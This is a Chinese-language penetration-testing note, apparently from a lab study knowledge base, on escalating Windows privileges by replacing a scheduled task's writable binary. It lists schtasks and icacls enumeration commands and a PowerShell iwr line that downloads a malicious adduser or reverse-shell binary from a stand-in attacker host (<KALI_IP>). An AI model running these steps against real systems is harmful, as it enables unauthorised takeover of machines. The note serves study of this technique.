# 💥 Windows 排程任務權限配置不當提權 (windows-scheduled-tasks)

本文件說明 Windows 環境中透過列舉排程任務（Scheduled Tasks）發現執行檔配置不當或權限過大所進行的本地特權提升手法。

---

## 🔍 漏洞成因與原理

Windows 排程工作（`Task Scheduler`）允許系統在特定時間、週期或系統事件發生時自動執行指定程式。排程任務常以高權限帳戶（如 `SYSTEM` 或本地管理員 `daveadmin`）的身分執行。

若高權限排程任務所呼叫的二進位檔案、腳本或其所在的目錄配置了寬鬆的 ACL 權限（例如一般使用者或群組擁有 `Write`、`Modify` 或 `Full Control` 權限），低權限使用者即可將其替換為惡意執行檔。當排程觸發時，惡意代碼將以任務配置之高權限身分執行，造成本地特權提升。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
使用 `schtasks` 列出系統所有排程任務並尋找非預設任務：
```cmd
schtasks /query /fo LIST /v
```
重點關注以下欄位：
- **`TaskName`**：任務名稱
- **`Task To Run`**：要執行的程式或腳本路徑
- **`Run As User`**：執行身分（如 `SYSTEM`、`Administrator` 或特定網管帳戶）
- **`Schedule Type` / `Next Run Time`**：觸發頻率與下次執行時間

### 2. 檢查目標二進位檔案 ACL
針對非系統預設路徑（如 `C:\Users\...`、`C:\ProgramData\...`）的排程程式，檢查檔案權限：
```cmd
icacls "C:\Users\steve\Pictures\BackendCacheCleanup.exe"
```
若輸出顯示目前使用者或 `Users` 群組擁有 `(F)` 或 `(M)` 權限：
```text
C:\Users\steve\Pictures\BackendCacheCleanup.exe CLIENTWK220\steve:(I)(F)
```
代表目前使用者可以直接覆寫或替換該執行檔。

### 3. 基本利用方法
1. **備份原執行檔**：
   ```powershell
   move C:\Users\steve\Pictures\BackendCacheCleanup.exe C:\Users\steve\Pictures\BackendCacheCleanup.exe.bak
   ```
2. **下載並替換惡意執行檔**（例如新增管理員程式或反彈 Shell）：
   ```powershell
   iwr -uri "http://<KALI_IP>:<PORT>/adduser.exe" -OutFile "C:\Users\steve\Pictures\BackendCacheCleanup.exe"
   ```
3. **等待排程觸發**：
   排程到期執行後，惡意程式碼即以 `Run As User` 指定之高權限帳號執行完成提權。

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[../Windows手法/Windows 提權]]（列舉系統排程發現高權限用戶 `daveadmin` 設定了每分鐘執行的任務 `\Microsoft\CacheCleanup`，指向 `C:\Users\steve\Pictures\BackendCacheCleanup.exe`。因一般帳戶對該檔案擁有完全控制 `(F)` 權限，替換為惡意二進位檔後等待排程執行，成功提升至 `daveadmin` 權限）。
